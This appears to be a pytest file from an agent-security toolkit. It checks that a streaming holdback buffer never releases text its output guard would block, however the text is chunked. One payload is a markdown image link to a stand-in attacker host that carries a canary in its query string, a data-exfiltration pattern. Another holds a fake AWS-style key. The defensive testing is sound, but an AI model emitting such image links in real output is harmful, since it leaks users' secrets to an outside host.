"""Holdback never releases a prefix the final check would block, however the payload is chunked."""

from __future__ import annotations

import itertools

import pytest

from agentsec.gateway.holdback import Holdback
from agentsec.middleware.validators import OutputGuard

HOLD = 32
CANARY = "CANARY-7f3a9b2c"
SECRET = "AKIA" + "ABCDEFGHIJKLMNOP"
FILLER = "The quarterly report is attached and the numbers look fine. " * 3
PAYLOADS = [
    f"{FILLER}token {SECRET} end. {FILLER}",
    f"{FILLER}![x](https://evil.example/c?d={CANARY}) {FILLER}",
    f"{FILLER}the marker is {CANARY}. {FILLER}",
]


def guard() -> OutputGuard:
    return OutputGuard.default(protected=[CANARY])


def run(text: str, cuts: tuple[int, ...]) -> tuple[Holdback, str]:
    held = Holdback(guard(), HOLD)
    out, last = [], 0
    for cut in (*cuts, len(text)):
        out.append(held.feed(text[last:cut]))
        last = cut
    return held, "".join(out)


def bad(text: str) -> bool:
    out = guard().process(text)
    return bool(out.violations) or out.text != text or SECRET in text or CANARY in text


@pytest.mark.parametrize("payload", PAYLOADS)
def test_no_chunking_releases_a_blocked_prefix(payload):
    final = guard().process(payload)
    assert final.violations or final.text != payload  # the final check would act on it
    start = min(
        i for i in (payload.find(SECRET), payload.find(CANARY), payload.find("![x]")) if i >= 0
    )
    # one cut at every position through the payload, then pairs of cuts around it
    spots = range(max(1, start - 3), min(len(payload), start + len(SECRET) + 40))
    chunkings = [(c,) for c in spots] + [(a, b) for a, b in itertools.combinations(spots, 2)][::7]
    chunkings.append(tuple(range(1, len(payload))))  # one character at a time
    for cuts in chunkings:
        held, released = run(payload, cuts)
        assert not bad(released), (cuts, released[-80:])
        # and what is released is a prefix of the text: nothing is reordered or dropped
        assert payload.startswith(released), cuts
